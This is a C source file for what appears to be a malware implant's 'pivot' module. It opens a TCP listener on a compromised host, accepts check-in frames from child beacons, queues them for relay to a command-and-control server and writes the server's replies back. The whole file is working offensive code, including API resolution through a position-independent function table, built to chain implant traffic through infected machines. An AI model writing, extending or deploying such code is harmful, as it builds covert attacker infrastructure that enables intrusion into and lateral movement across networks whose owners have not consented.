/*
 * pivot.c - beacon->beacon pivot relay (wire task 21 "pivot"; see pivot.h
 * and docs/protocol.md "Pivoting").
 *
 * The listener side of frame chaining: one TCP accept thread feeds relay
 * slots, one reader thread per accepted connection reads the child's
 * single check-in frame and queues it for the parent's next check-in
 * (CI_RELAY records); the beacon thread writes the server's RS_RELAY-wrapped
 * response back to the slot socket and reaps stale slots. Networking
 * mirrors tcp.c: the same recv_exact/send_all shapes, winsock already up
 * (the beacon loop ran the transport init), slots resolved through the api
 * table (bind/listen/accept were added for this module).
 */

#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "pivot.h"

#include "pic_api.h"
#include "pic_alloc.h"
#include "util.h"
#include "wire.h"

#include <string.h>

/* A half-open child connection frees its own slot after this long (the
 * reader thread's recv timeout); the reply write is bounded by
 * IMPLANT_NET_TIMEOUT so a dead child never stalls the beacon loop. */
#define PIVOT_RECV_TIMEOUT_MS 120000
/* A relayed child frame bigger than this is dropped (the declared body
 * length is attacker-controlled until the frame is read). */
#define PIVOT_MAX_FRAME (32u * 1024u * 1024u)
/* Slot reaping (pivot_sweep): an orphan (carrying check-in acked, no
 * RS_RELAY seen) lives this long; a frame stuck behind a failing
 * transport this long. */
#define PIVOT_ORPHAN_MS  (60 * 1000)
#define PIVOT_QUEUED_MS  (30 * 60 * 1000)

#define PV_BAD_SOCK ((UINT_PTR)(~(UINT_PTR)0)) /* INVALID_SOCKET, table type */

/* ------------------------------------------------------------------ */
/* state                                                              */
/* ------------------------------------------------------------------ */

typedef struct {
    int      in_use;
    uint64_t rel_id;     /* monotonic per parent process; never reused */
    UINT_PTR sock;
    uint8_t *frame;      /* queued child frame (complete, header incl.) */
    size_t   frame_len;
    int      queued;     /* 1 once the reader thread stored a frame */
    ULONGLONG tick;      /* pv_now() at accept / queue / ack (sweep clock) */
} pivot_slot;

/* Reader-thread argument: the slot INDEX plus the rel_id captured at
 * accept time. The thread re-checks (in_use, rel_id) under the lock before
 * every touch, so a slot freed and recycled by stop/sweep can never be
 * double-freed by a lagging reader thread. */
typedef struct {
    uint32_t idx;
    uint64_t rel_id;
} pv_relay_arg;

static pivot_slot g_slots[PIVOT_MAX_SLOTS];
static volatile LONG g_lock; /* spinlock; first thing touched, never reset */
static UINT_PTR g_listener;  /* 0 when not running */
static uint32_t g_port;
static int g_running;
static volatile LONG g_accepting; /* accept thread keeps running */
static uint64_t g_next_rel_id = 1;

static void pv_lock(void)
{
    while (InterlockedCompareExchange(&g_lock, 1, 0) != 0) {
        api.Sleep(0);
    }
}

static void pv_unlock(void)
{
    InterlockedExchange(&g_lock, 0);
}

static ULONGLONG pv_now(void)
{
    return api.GetTickCount64 ? api.GetTickCount64() : 0;
}

/* ------------------------------------------------------------------ */
/* socket helpers (tcp.c shapes, api-table typed)                     */
/* ------------------------------------------------------------------ */

/* Receives exactly len bytes, or -1 on socket error/close/timeout. Each
 * recv is bounded by the slot's SO_RCVTIMEO. */
static int pv_recv_exact(UINT_PTR s, void *out, size_t len)
{
    size_t got = 0;
    char *p = (char *)out;
    while (got < len) {
        int n = api.recv(s, p + got, (int)(len - got), 0);
        if (n > 0) {
            got += (size_t)n;
        } else if (n == 0) {
            return -1; /* orderly shutdown mid-frame */
        } else {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1; /* includes WSAETIMEDOUT / WSAEWOULDBLOCK */
        }
    }
    return 0;
}

/* send() on a blocking socket may transfer fewer bytes than requested;
 * loop until the whole frame is out, resuming after WSAEINTR. The reply
 * write is bounded by SO_SNDTIMEO, so a stalled child cannot wedge the
 * beacon loop. */
static int pv_send_all(UINT_PTR s, const void *data, size_t len)
{
    const char *p = (const char *)data;
    size_t sent = 0;
    while (sent < len) {
        int n = api.send(s, p + sent, (int)(len - sent), 0);
        if (n < 0) {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1;
        }
        if (n == 0) {
            return -1;
        }
        sent += (size_t)n;
    }
    return 0;
}

static void pv_set_timeout(UINT_PTR s, int sockopt, DWORD ms)
{
    api.setsockopt(s, SOL_SOCKET, sockopt, (const char *)&ms, sizeof(ms));
}

/* ------------------------------------------------------------------ */
/* slot lifecycle                                                     */
/* ------------------------------------------------------------------ */

/* Frees a slot the CALLER still owns the exclusivity for (accept-side
 * failure / reader-thread give-up): rel_id must still match, or stop /
 * sweep already recycled the index. */
static void pivot_slot_drop(uint32_t idx, uint64_t rel_id)
{
    pivot_slot *slot = &g_slots[idx];
    pv_lock();
    if (slot->in_use && slot->rel_id == rel_id) {
        slot->in_use = 0;
        api.closesocket(slot->sock);
    }
    pv_unlock();
}

/* Reader thread: reads the child's ONE complete frame (the tcp transport
 * opens a fresh connection per check-in) and queues it. Exits after the
 * frame is stored or the read fails - the slot then belongs to the beacon
 * thread (deliver / sweep / stop). */
static DWORD WINAPI pv_relay_thread(LPVOID arg)
{
    pv_relay_arg *ra = (pv_relay_arg *)arg;
    const uint32_t idx = ra->idx;
    const uint64_t rel_id = ra->rel_id;
    xfree(ra);

    pivot_slot *slot = &g_slots[idx];
    pv_lock();
    int mine = slot->in_use && slot->rel_id == rel_id;
    pv_unlock();
    if (!mine) {
        return 0; /* stop already recycled this slot */
    }

    uint8_t header[WIRE_HEADER_LEN];
    if (pv_recv_exact(slot->sock, header, sizeof(header)) != 0 ||
        header[0] != WIRE_MAGIC_0 || header[1] != WIRE_MAGIC_1 ||
        header[2] != WIRE_MAGIC_2 || header[3] != WIRE_VERSION) {
        pivot_slot_drop(idx, rel_id);
        return 0;
    }
    uint32_t body_len = (uint32_t)header[5] |
                        ((uint32_t)header[6] << 8) |
                        ((uint32_t)header[7] << 16) |
                        ((uint32_t)header[8] << 24);
    if (body_len > PIVOT_MAX_FRAME) {
        debug_log("pivot: child frame too large (%u bytes)", body_len);
        pivot_slot_drop(idx, rel_id);
        return 0;
    }

    size_t total = WIRE_HEADER_LEN + (size_t)body_len;
    uint8_t *frame = (uint8_t *)xmalloc(total);
    if (!frame) {
        pivot_slot_drop(idx, rel_id);
        return 0;
    }
    memcpy(frame, header, WIRE_HEADER_LEN);
    if (body_len && pv_recv_exact(slot->sock, frame + WIRE_HEADER_LEN,
                                  body_len) != 0) {
        xfree(frame);
        pivot_slot_drop(idx, rel_id);
        return 0;
    }

    /* Queue it for the next check-in (rel_id re-check: stop may have
     * recycled the index while the child was mid-frame). */
    pv_lock();
    if (slot->in_use && slot->rel_id == rel_id) {
        slot->frame = frame;
        slot->frame_len = total;
        slot->queued = 1;
        slot->tick = pv_now();
        pv_unlock();
        debug_log("pivot: queued child frame (%lu bytes) for relay id %llu",
                  (unsigned long)total, (unsigned long long)rel_id);
    } else {
        pv_unlock();
        xfree(frame);
    }
    return 0;
}

/* Accepts one connection into a free slot and spawns its reader thread.
 * A full table closes the new connection immediately - the child's check-in
 * simply fails and retries on its next beacon. */
static void pv_spawn_relay(UINT_PTR sock)
{
    pv_lock();
    int idx = -1;
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        if (!g_slots[i].in_use) {
            idx = i;
            break;
        }
    }
    if (idx < 0) {
        pv_unlock();
        debug_log("pivot: slot table full, dropping a connection");
        api.closesocket(sock);
        return;
    }
    pivot_slot *slot = &g_slots[idx];
    slot->in_use = 1;
    slot->rel_id = g_next_rel_id++;
    slot->sock = sock;
    slot->frame = NULL;
    slot->frame_len = 0;
    slot->queued = 0;
    slot->tick = pv_now();
    pv_relay_arg *ra = (pv_relay_arg *)xmalloc(sizeof(*ra));
    uint64_t rel_id = slot->rel_id;
    pv_unlock();

    if (!ra) {
        pivot_slot_drop((uint32_t)idx, rel_id);
        return;
    }
    ra->idx = (uint32_t)idx;
    ra->rel_id = rel_id;

    /* A silent child frees its own slot after the recv timeout; the reply
     * write is bounded so a dead child cannot stall the beacon. */
    pv_set_timeout(sock, SO_RCVTIMEO, PIVOT_RECV_TIMEOUT_MS);
    pv_set_timeout(sock, SO_SNDTIMEO, IMPLANT_NET_TIMEOUT);

    if (!api.CreateThread(NULL, 0, pv_relay_thread, ra, 0, NULL)) {
        xfree(ra);
        pivot_slot_drop((uint32_t)idx, rel_id);
    }
}

static DWORD WINAPI pv_accept_thread(LPVOID arg)
{
    (void)arg;
    while (InterlockedCompareExchange(&g_accepting, 1, 0) != 0) {
        UINT_PTR s = api.accept(g_listener, NULL, NULL);
        if (s == PV_BAD_SOCK) {
            if (!InterlockedCompareExchange(&g_accepting, 1, 0)) {
                break; /* pivot_stop closed the listener */
            }
            api.Sleep(50);
            continue;
        }
        pv_spawn_relay(s);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* public API                                                         */
/* ------------------------------------------------------------------ */

int pivot_start(uint32_t port, const char *bind)
{
    if (!api.socket || !api.bind || !api.listen || !api.accept ||
        !api.setsockopt || !api.closesocket || !api.htons ||
        !api.inet_pton || !api.CreateThread || !api.GetTickCount64 ||
        !api.recv || !api.send || !api.WSAGetLastError) {
        debug_log("pivot: ws2_32 slots unresolved");
        return -1;
    }

    pv_lock();
    if (g_running && g_port == port) {
        pv_unlock();
        return 1; /* already listening on this port: no-op */
    }
    int replace = g_running;
    pv_unlock();
    if (replace) {
        pivot_stop(); /* a different port means a new listener */
    }

    const char *host = (bind && *bind) ? bind : PIVOT_DEFAULT_BIND;
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = api.htons((unsigned short)port);
    if (api.inet_pton(AF_INET, host, &addr.sin_addr) != 1) {
        debug_log("pivot: bad bind address '%s'", host);
        return -1;
    }

    UINT_PTR ls = api.socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (ls == PV_BAD_SOCK) {
        debug_log("pivot: socket() failed (err=%d)", api.WSAGetLastError());
        return -1;
    }
    /* SO_REUSEADDR keeps a replace-after-TIME_WAIT bindable (Windows
     * semantics: it lifts the exclusive-bind restriction). */
    int one = 1;
    api.setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, (const char *)&one,
                   sizeof(one));
    if (api.bind(ls, (const struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        api.listen(ls, 16) != 0) {
        debug_log("pivot: bind/listen on %s:%u failed (err=%d)", host, port,
                  api.WSAGetLastError());
        api.closesocket(ls);
        return -1;
    }

    pv_lock();
    memset(g_slots, 0, sizeof(g_slots)); /* stop closed the old ones */
    g_listener = ls;
    g_port = port;
    g_running = 1;
    InterlockedExchange(&g_accepting, 1);
    pv_unlock();

    if (!api.CreateThread(NULL, 0, pv_accept_thread, NULL, 0, NULL)) {
        pv_lock();
        g_running = 0;
        InterlockedExchange(&g_accepting, 0);
        g_listener = 0;
        pv_unlock();
        api.closesocket(ls);
        return -1;
    }
    debug_log("pivot: listening on %s:%u (%d relay slots%s)", host, port,
              PIVOT_MAX_SLOTS, replace ? ", replaced previous listener" : "");
    return 0;
}

int pivot_stop(void)
{
    pv_lock();
    if (!g_running) {
        pv_unlock();
        return -1;
    }
    g_running = 0;
    InterlockedExchange(&g_accepting, 0);
    UINT_PTR ls = g_listener;
    g_listener = 0;
    /* Close every slot; reader threads re-check their rel_id under the
     * lock and back off (a recycled index can never be double-freed). */
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        pivot_slot *slot = &g_slots[i];
        if (slot->in_use) {
            slot->in_use = 0;
            xfree(slot->frame);
            slot->frame = NULL;
            slot->queued = 0;
            api.closesocket(slot->sock);
        }
    }
    pv_unlock();
    api.closesocket(ls);
    debug_log("pivot: listener stopped");
    return 0;
}

int pivot_active(uint32_t *port_out)
{
    pv_lock();
    int on = g_running;
    if (port_out && on) {
        *port_out = g_port;
    }
    pv_unlock();
    return on;
}

size_t pivot_relay_refs(pivot_relay_ref *out)
{
    size_t n = 0;
    pv_lock();
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        pivot_slot *slot = &g_slots[i];
        if (slot->in_use && slot->queued && slot->frame) {
            out[n].rel_id = slot->rel_id;
            out[n].frame = slot->frame;
            out[n].len = slot->frame_len;
            n++;
        }
    }
    pv_unlock();
    return n;
}

void pivot_clear_relays(void)
{
    pv_lock();
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        pivot_slot *slot = &g_slots[i];
        if (slot->in_use && slot->queued) {
            xfree(slot->frame);
            slot->frame = NULL;
            slot->frame_len = 0;
            /* The slots stay until their reply arrives (orphan state);
             * the sweep clock starts at the ack. */
            slot->tick = pv_now();
        }
    }
    pv_unlock();
}

int pivot_deliver(uint64_t rel_id, const void *frame, size_t len)
{
    pv_lock();
    pivot_slot *slot = NULL;
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        if (g_slots[i].in_use && g_slots[i].rel_id == rel_id) {
            slot = &g_slots[i];
            break;
        }
    }
    if (!slot) {
        pv_unlock();
        return 0; /* stale/desynced rel_id: the parent session goes on */
    }
    UINT_PTR sock = slot->sock;
    /* Take the slot out of the table first: the (bounded) reply write
     * below needs no lock, and nothing references the slot afterwards. */
    slot->in_use = 0;
    xfree(slot->frame);
    slot->frame = NULL;
    slot->frame_len = 0;
    slot->queued = 0;
    pv_unlock();

    int ok = pv_send_all(sock, frame, len);
    api.closesocket(sock);
    if (ok != 0) {
        debug_log("pivot: reply write to relay id %llu failed (err=%d)",
                  (unsigned long long)rel_id, api.WSAGetLastError());
    } else {
        debug_log("pivot: delivered reply for relay id %llu (%lu bytes)",
                  (unsigned long long)rel_id, (unsigned long)len);
    }
    return ok == 0 ? 1 : 0;
}

void pivot_sweep(void)
{
    ULONGLONG now = pv_now();
    pv_lock();
    for (int i = 0; i < PIVOT_MAX_SLOTS; i++) {
        pivot_slot *slot = &g_slots[i];
        if (!slot->in_use || !slot->queued) {
            continue; /* CONNECTED slots self-clean on the recv timeout */
        }
        ULONGLONG age = now - slot->tick;
        int orphan = !slot->frame && age > PIVOT_ORPHAN_MS;
        int stuck = slot->frame && age > PIVOT_QUEUED_MS;
        if (orphan || stuck) {
            slot->in_use = 0;
            xfree(slot->frame);
            slot->frame = NULL;
            slot->queued = 0;
            api.closesocket(slot->sock);
            debug_log("pivot: reaped %s relay slot %u",
                      orphan ? "orphaned" : "stuck", i);
        }
    }
    pv_unlock();
}
